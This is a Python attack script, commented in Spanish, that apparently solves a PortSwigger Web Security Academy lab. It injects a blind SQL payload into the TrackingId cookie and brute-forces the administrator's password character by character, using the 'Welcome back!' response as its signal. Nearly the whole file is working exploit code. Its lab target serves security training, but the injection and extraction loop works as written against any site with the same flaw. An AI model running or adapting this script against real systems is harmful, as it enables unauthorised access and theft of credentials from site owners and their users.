#!/usr/bin/env python3
from pwn import *
import requests
import signal
import sys
import string
import urllib3

# Desactivar advertencias de certificados SSL no verificados
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Manejar Ctrl+C para salir limpiamente
def def_handler(sig, frame):
    print("\n\n[!] Saliendo...\n")
    sys.exit(1)

signal.signal(signal.SIGINT, def_handler)

# Variables globales (actualiza la URL y la cookie TrackingId de tu laboratorio)
url = 'https://0aa6001703fbe87e806cd061009e0082.web-security-academy.net/'
tracking_id = 'QsJjPjPfvOjChOiN'
characters = string.ascii_lowercase + string.digits

def makeSQLi():
    password = ''
    p1 = log.progress("Fuerza bruta SQLi")
    p1.status("Iniciando ataque Blind SQLi...")

    p2 = log.progress("Password")

    # Rango de posiciones (1 al 20; amplía si la contraseña es más larga)
    for position in range(1, 21):
        found_char = False
        for char in characters:
            payload = f"' AND (SELECT SUBSTRING(password,{position},1) FROM users WHERE username='administrator')='{char}'--"
            cookies = {
                'TrackingId': tracking_id + payload
            }

            p1.status(f"Probando posición {position}: {char}")

            try:
                r = requests.get(url, cookies=cookies, verify=False, timeout=10)
            except requests.RequestException as e:
                log.failure(f"Error de conexión: {e}")
                sys.exit(1)

            if "Welcome back!" in r.text:
                password += char
                p2.status(password)
                found_char = True
                break

        # Si recorrió todos los caracteres y no encontró nada, ya terminó la contraseña
        if not found_char:
            break

    p1.success("Proceso finalizado")
    p2.success(password)

if __name__ == '__main__':
    makeSQLi()
